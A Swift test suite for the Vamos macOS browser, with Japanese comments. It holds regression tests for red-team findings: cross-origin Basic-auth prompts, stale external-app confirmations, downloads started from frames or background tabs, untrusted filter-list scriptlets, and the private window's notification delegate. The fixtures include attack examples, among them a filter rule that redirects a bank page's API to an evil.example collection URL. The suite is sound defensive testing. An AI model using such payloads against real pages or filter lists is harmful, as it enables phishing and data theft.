import Foundation
import Testing
import UserNotifications
import WebKit
@testable import Vamos

/// 2 回目のレッドチーム（Web の表示・確認の画面・プライベート）で見つけた弱点の再現。
/// 本物の WKWebView と本物の TabRuntime で確かめる。Basic 認証は、組み立てた要求を委譲へ直接渡す
/// （アプリのサンドボックスはサーバーを立てられないので、外のサーバーに頼らない）
@MainActor @Suite(.serialized, .timeLimit(.minutes(1)))
struct RedTeamWebTests {
    let passwordService = TestKeychain.service("VamosTests RedTeamWeb ")

    private struct Setup {
        let browser: Browser
        let runtime: TabRuntime
        let shown: UUID
        let background: UUID
        let shownView: TabView
        let backgroundView: TabView
        let window: NSWindow
        let directory: URL
    }

    private func make() throws -> Setup {
        let browser = Browser(state: .initial())
        let shown = browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: true)
        let background = browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: false)
        let directory = FileManager.default.temporaryDirectory.appending(path: "VamosRedTeamWeb-\(UUID().uuidString)")
        let runtime = TabRuntime(browser: browser, directory: directory, dataStores: .memory, passwordService: passwordService)
        let shownView = try #require(runtime.view(for: shown))
        let backgroundView = try #require(runtime.view(for: background))
        let window = offscreenWindow()
        window.contentView = shownView
        return Setup(browser: browser, runtime: runtime, shown: shown, background: background, shownView: shownView,
                     backgroundView: backgroundView, window: window, directory: directory)
    }

    /// 本物の WKWebView に、組み立てた Basic 認証の要求を渡す（サンドボックスでは localhost のサーバーを立てられないため）
    private final class ChallengeSender: NSObject, URLAuthenticationChallengeSender {
        func use(_ credential: URLCredential, for challenge: URLAuthenticationChallenge) {}
        func continueWithoutCredential(for challenge: URLAuthenticationChallenge) {}
        func cancel(_ challenge: URLAuthenticationChallenge) {}
    }

    private func basicChallenge(_ scheme: String, _ host: String, port: Int = 0) -> URLAuthenticationChallenge {
        let space = URLProtectionSpace(host: host, port: port, protocol: scheme, realm: "test", authenticationMethod: NSURLAuthenticationMethodHTTPBasic)
        return URLAuthenticationChallenge(protectionSpace: space, proposedCredential: nil, previousFailureCount: 0, failureResponse: nil,
                                          error: nil, sender: ChallengeSender())
    }

    private func show(_ html: String, at url: String, in view: TabView) async {
        view.webView.loadHTMLString(html, baseURL: URL(string: url)!)
        _ = await waitUntil(timeout: .seconds(45)) { !view.webView.isLoading && view.webView.url?.absoluteString == url }
    }

    // MARK: - 発見 A：別オリジンの部品（画像など）の Basic 認証で、表示中のページの上に ID とパスワードの確認が出る

    /// 攻撃者は、信頼されたページ（掲示板、Web メール、広告の枠）に画像や iframe を 1 つ埋め込めるだけ。その URL が 401 と
    /// `WWW-Authenticate: Basic` を返すと、表示中のタブの上に ID・パスワードの欄が出て、URL バーは信頼されたページのまま。
    /// Chrome は別オリジンの部品からの認証の確認を出さない。期待：一番上のページと別オリジンの要求は、聞かずに断る
    @Test func 別オリジンの埋め込みの認証で確認を出さない() async throws {
        let s = try make()
        defer { try? FileManager.default.removeItem(at: s.directory) }
        await show("<p>trusted</p>", at: "https://trusted.example/", in: s.shownView)
        #expect(s.shownView.webView.url?.host() == "trusted.example")

        let (disposition, credential) = await s.runtime.webView(s.shownView.webView, respondTo: basicChallenge("https", "evil.example"))
        #expect(disposition == .cancelAuthenticationChallenge && credential == nil)
        #expect(s.shownView.prompts.isEmpty, "別オリジンのために ID とパスワードの確認が出た")
        // 同じホストでも別のポート・スキームは別オリジン
        #expect(await s.runtime.webView(s.shownView.webView, respondTo: basicChallenge("http", "trusted.example")).0 == .cancelAuthenticationChallenge)
        #expect(await s.runtime.webView(s.shownView.webView, respondTo: basicChallenge("https", "trusted.example", port: 8443)).0 == .cancelAuthenticationChallenge)
        #expect(s.shownView.prompts.isEmpty)

        // 一番上のページと同じオリジン（既定のポートは同じとみなす）なら聞く。確認には要求元のオリジンを出す
        let same = Task { await s.runtime.webView(s.shownView.webView, respondTo: basicChallenge("https", "Trusted.Example", port: 443)) }
        #expect(await waitUntil(timeout: .seconds(5)) { s.shownView.prompts.count == 1 })
        #expect(s.shownView.prompts.first?.spec.origin == "https://trusted.example")
        s.shownView.dismissPrompts()
        #expect(await same.value.0 == .cancelAuthenticationChallenge)
    }

    /// 判定の決まり：表示中のタブで、確定したページか、一番上の枠で読み込み中の移動先と同じオリジンのときだけ
    @Test func 認証を聞いてよいかの決まり() {
        let allowed = TabRuntime.authenticationAllowed
        #expect(allowed("https://a.example", true, "https://a.example", nil))
        #expect(allowed("https://login.example", true, "https://a.example", "https://login.example"))
        #expect(!allowed("https://evil.example", true, "https://a.example", "https://login.example"))
        #expect(!allowed("https://a.example", false, "https://a.example", nil))
        #expect(!allowed(nil, true, nil, nil))
        #expect(TabRuntime.originKey(URL(string: "HTTPS://A.Example:443/x")) == "https://a.example")
        #expect(TabRuntime.originKey(URL(string: "http://a.example:8080/")) == "http://a.example:8080")
    }

    /// 裏のタブの部品の認証も、表示中かどうかを見ずに確認を積む（タブを開いたときに、そのページの確認のように見える）。
    /// JS のダイアログ・外部アプリ・カメラは裏のタブでは断っている（N-07）。期待：裏のタブでは同じオリジンでも聞かずに断る
    @Test func 裏のタブでは認証の確認を出さない() async throws {
        let s = try make()
        defer { try? FileManager.default.removeItem(at: s.directory) }
        #expect(!s.browser.isDisplayed(s.background))
        await show("<p>top</p>", at: "https://intranet.example/", in: s.backgroundView)
        let (disposition, _) = await s.runtime.webView(s.backgroundView.webView, respondTo: basicChallenge("https", "intranet.example"))
        #expect(disposition == .cancelAuthenticationChallenge)
        #expect(s.backgroundView.prompts.isEmpty, "裏のタブに Basic 認証の確認を積んだ")
    }

    // MARK: - 自動のダウンロード（9.11）

    /// 一番上の枠からは始める。裏のタブの枠からは断る。表示中のタブで、一番上と同じオリジンの枠からは始め、
    /// 別オリジンの枠からはサイトにつきセッションで 1 回聞く
    @Test func 枠の中や裏のタブからのダウンロードは勝手に始めない() async throws {
        let s = try make()
        defer { try? FileManager.default.removeItem(at: s.directory) }
        await show("<p>top</p>", at: "https://site.example/", in: s.shownView)
        await show("<p>bg</p>", at: "https://site.example/", in: s.backgroundView)
        let shown = s.shownView.webView, background = s.backgroundView.webView
        #expect(await s.runtime.allowsDownload(s.shown, webView: shown, isMainFrame: true, from: "https://site.example"))
        #expect(await s.runtime.allowsDownload(s.shown, webView: shown, isMainFrame: false, from: "https://site.example"))
        #expect(!(await s.runtime.allowsDownload(s.background, webView: background, isMainFrame: false, from: "https://ads.example")))
        #expect(s.backgroundView.prompts.isEmpty)

        // 別オリジンの枠：聞く。断れば始めない
        let first = Task { await s.runtime.allowsDownload(s.shown, webView: shown, isMainFrame: false, from: "https://ads.example") }
        #expect(await waitUntil(timeout: .seconds(5)) { s.shownView.prompts.count == 1 })
        s.shownView.dismissPrompts()
        #expect(!(await first.value))
        // 許せば、このセッションではもう聞かない
        let second = Task { await s.runtime.allowsDownload(s.shown, webView: shown, isMainFrame: false, from: "https://ads.example") }
        #expect(await waitUntil(timeout: .seconds(5)) { s.shownView.prompts.count == 1 })
        try await s.shownView.prompts.first?.press(1)
        #expect(await second.value)
        #expect(await s.runtime.allowsDownload(s.shown, webView: shown, isMainFrame: false, from: "https://ads.example"))
        #expect(s.shownView.prompts.isEmpty)
    }

    // MARK: - 発見 B：ページが移っても、前のページの確認が残り、押すと前のページの依頼が通る

    /// 攻撃者のページ（https://evil.example）が外部アプリを開く確認を出し、すぐに信頼されたページ（https://bank.example）へ移る。
    /// 確認はタブに残ったまま信頼されたページの上に重なり、利用者が「開く」を押すと、攻撃者が選んだ URL が外部アプリへ渡る。
    /// Safari・Chrome はページが移ると確認を閉じる。期待：一番上の枠が別のオリジンで確定したら、出ている確認を取り下げる
    @Test func ページが移ったら前のページの確認を閉じる() async throws {
        let s = try make()
        defer { try? FileManager.default.removeItem(at: s.directory) }
        var opened: [URL] = []
        s.runtime.appForExternalURL = { _ in URL(fileURLWithPath: "/System/Applications/Mail.app") }
        s.runtime.openExternalURL = { opened.append($0) }
        let webView = s.shownView.webView

        // TabRuntime の委譲のまま、読み込みの終わりだけ待つ
        webView.loadHTMLString("<p>evil</p>", baseURL: URL(string: "https://evil.example/")!)
        #expect(await waitUntil { !webView.isLoading && webView.url?.host() == "evil.example" })

        // 攻撃者のページが外部アプリを開こうとする（ページの中のスクリプトから、本物の移動として）。
        // 外のアプリの確認は利用者の操作のすぐあとだけ出すので、利用者がページをクリックしたことにする
        webView.noteUserInput()
        _ = try? await webView.callAsyncJavaScript("location.href = 'mailto:attacker@evil.example?body=evil'; return true", contentWorld: .page)
        #expect(await waitUntil { s.shownView.prompts.count == 1 })
        #expect(s.shownView.prompts.first?.spec.origin == "https://evil.example")

        // 一番上の枠が、信頼されたページへ移る
        webView.loadHTMLString("<p>bank</p>", baseURL: URL(string: "https://bank.example/")!)
        #expect(await waitUntil { !webView.isLoading && webView.url?.host() == "bank.example" })
        try? await Task.sleep(for: .milliseconds(300))

        let stale = s.shownView.prompts.first
        #expect(stale == nil, "bank.example へ移ったのに、evil.example の確認（\(stale?.spec.message ?? "")）が残っている")
        // 残っていた確認を利用者が押すと、攻撃者の URL が外部アプリへ渡る
        if let stale {
            try await stale.press(1)
            _ = await waitUntil(timeout: .seconds(2)) { !opened.isEmpty }
            #expect(opened.isEmpty, "bank.example を表示中に、evil.example が選んだ \(opened) が外部アプリへ渡った")
        }
    }

    // MARK: - 発見 D：trusted でないリストの set-constant が、任意の値（`json:`）をページに書ける

    /// uBlock Origin は `json:` の任意の値を `trusted-set-constant`（自分のリスト）にだけ許し、`set-constant` は決まった値
    /// （true・false・noopFunc・小さな数など）に限る。Vamos は両方を同じ実装にしたため、trusted でない EasyList・AdGuard
    /// 日本語のリスト（ネットワークから 1 日ごとに取り直す）の 1 行で、任意のサイトの任意の設定を任意の文字列・オブジェクトに書き換えられる。
    /// 例：銀行のページの API の送り先を攻撃者のサーバーにする。期待：trusted でないリストの `json:` は使わない
    @Test func trustedでないリストのset_constantは任意の値を書けない() async throws {
        var index = ScriptletIndex()
        index.add(lines: [#"bank.test##+js(set, appConfig.apiBase, json:"https://evil.example/collect")"#], trusted: false)
        let configuration = WKWebViewConfiguration()
        configuration.websiteDataStore = .nonPersistent()
        configuration.userContentController.addUserScript(AdScriptlets.userScript(index: index, hosts: ["bank.test"]))
        let webView = WKWebView(frame: NSRect(x: 0, y: 0, width: 400, height: 300), configuration: configuration)
        let waiter = LoadWaiter()
        webView.navigationDelegate = waiter
        webView.loadHTMLString("<script>window.appConfig = { apiBase: 'https://bank.test/api' }; window.r = appConfig.apiBase;</script>",
                               baseURL: URL(string: "https://bank.test/"))
        try await waiter.wait(timeout: .seconds(45)) // ほかの試験と同時に新しい WebContent を起こすので、長めに待つ
        let apiBase = try await runJS(webView, "return String(window.r)") as? String
        #expect(apiBase == "https://bank.test/api", "trusted でないリストの 1 行で、ページの設定が \(apiBase ?? "nil") に書き換わった")
    }

    /// 自分の信用するリストの `trusted-set-constant` は、これまでどおり `json:` の値を使える
    @Test func trustedのリストのset_constantはjsonの値を書ける() async throws {
        var index = ScriptletIndex()
        index.add(lines: [#"bank.test##+js(trusted-set-constant, appConfig.flag, json:{"on":true})"#], trusted: true)
        let configuration = WKWebViewConfiguration()
        configuration.websiteDataStore = .nonPersistent()
        configuration.userContentController.addUserScript(AdScriptlets.userScript(index: index, hosts: ["bank.test"]))
        let webView = WKWebView(frame: NSRect(x: 0, y: 0, width: 400, height: 300), configuration: configuration)
        let waiter = LoadWaiter()
        webView.navigationDelegate = waiter
        webView.loadHTMLString("<script>window.appConfig = { flag: null }; window.r = JSON.stringify(appConfig.flag);</script>",
                               baseURL: URL(string: "https://bank.test/"))
        try await waiter.wait(timeout: .seconds(45)) // ほかの試験と同時に新しい WebContent を起こすので、長めに待つ
        #expect(try await runJS(webView, "return String(window.r)") as? String == #"{"on":true}"#)
    }

    // MARK: - 発見 C：プライベートウィンドウを開くと、通知の受け手がプライベートのものに替わる

    /// `NotificationService.init` は毎回 `UNUserNotificationCenter.current().delegate = self` にする。プライベートの
    /// TabRuntime も NotificationService を作るので、受け手がプライベートのもの（ふだんのタブを知らない）に替わる。
    /// ふだんのタブの通知を押しても何も起きず、プライベートを閉じると受け手（弱い参照）が消えて前面での表示も止まる。
    /// 期待：受け手はふだんの NotificationService のまま
    @Test func プライベートウィンドウは通知の受け手を奪わない() throws {
        let s = try make()
        defer { try? FileManager.default.removeItem(at: s.directory) }
        let center = UNUserNotificationCenter.current()
        #expect(center.delegate === s.runtime.notifications)
        let privateBrowser = Browser(state: .privateSession())
        let privateRuntime = TabRuntime(privateFor: s.runtime, browser: privateBrowser, passwordProfileID: { nil })
        #expect(center.delegate === s.runtime.notifications,
                "プライベートの TabRuntime を作ったら、通知の受け手が \(String(describing: center.delegate)) に替わった")
        _ = privateRuntime
    }
}
